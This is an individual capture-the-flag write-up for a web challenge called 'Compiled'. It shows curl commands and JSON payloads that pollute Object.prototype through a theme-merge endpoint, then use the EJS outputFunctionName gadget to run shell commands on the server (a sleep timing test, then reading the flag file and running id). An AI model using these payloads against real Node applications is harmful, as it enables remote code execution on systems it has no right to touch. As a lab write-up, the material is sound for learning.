---
title: "Compiled"
summary: "An unsafe recursive merge of a theme JSON pollutes Object.prototype; the EJS outputFunctionName gadget turns the pollution into code execution and exfiltrates the flag into the preview."
---

*HackTheWeb CTF 2026 (WebverseLabs × Peshawar Pentesters). Individual write-up, played under the handle **r0r0**. Flags are redacted on purpose (`WEBVERSE{REDACTED}`).*

## Briefing

> Compiled is a link-in-bio page builder. A theme customizer saves colors, background and button style, then reloads a live preview. **Look closely at how the customizer saves those settings.**

## Recon

- **Node / Express** stack (`x-powered-by: Express`, signed `compiled_sid` cookie).
- Builder at `/edit`, live render at `/preview`.
- `js/editor.js`: the theme is sent as **JSON** to `POST /api/theme` (nested objects, e.g. `button:{radius}`).
- Hint in the UI: "Theme changes are saved as a **config object** and **merged** into your page." → a **recursive merge** of a user-controlled object in Node = **Prototype Pollution**.

## Exploitation

### 1. Global prototype pollution

The theme merge does not filter special keys. We inject through `__proto__`:

```bash
curl -b jar -X POST "$U/api/theme" -H 'Content-Type: application/json' \
  --data '{"__proto__":{"polluted":"PWNED123"}}'
```

Proof that it is `Object.prototype` (global), not just the theme object: a **fresh session** doing `POST /api/theme {}` and a **different endpoint** `POST /api/profile {}` also return `"polluted":"PWNED123"`. Every object in the process now inherits our properties.

### 2. From pollution to RCE (EJS gadget)

`/preview` is rendered **server-side** (whitespace artifacts typical of **EJS**). EJS reads its compilation options from an object that, lacking an own key, **falls back onto `Object.prototype`**. The known gadget: **`outputFunctionName`**, which EJS inserts verbatim into the compiled function (`var <outputFunctionName> = __append;`).

Time-based confirmation:

```json
{"__proto__":{"outputFunctionName":"x;global.process.mainModule.require('child_process').execSync('sleep 6');x"}}
```

`GET /preview` takes **~7 s** = RCE confirmed.

### 3. Exfiltration

The injected code runs **inside the EJS function body**, where `__append` (the output buffer) is reachable. We write the command output straight into the preview HTML:

```json
{"__proto__":{"outputFunctionName":"x = __append; __append(global.process.mainModule.require('child_process').execSync('cat /flag* 2>/dev/null; echo ---; id').toString()); var y"}}
```

```bash
U="https://<instance>.webverselabs-pro.com"
# 1) pollute outputFunctionName (JSON above via --data @payload.json)
curl -sk -b jar -X POST "$U/api/theme" -H 'Content-Type: application/json' --data @payload.json
# 2) trigger the render: the output appears in the page
curl -sk -b jar "$U/preview" | grep -oE 'WEBVERSE\{[^}]+\}'
```

Result in the preview:

```
WEBVERSE{REDACTED}
---
uid=1100(compiled) gid=1100(compiled) groups=1100(compiled)
```

## Recap

**Chain:** `POST /api/theme {"__proto__":{...}}` pollutes `Object.prototype` (recursive merge) → EJS `outputFunctionName` gadget → RCE → `__append(execSync('cat /flag*'))` spits the flag back into `/preview`.
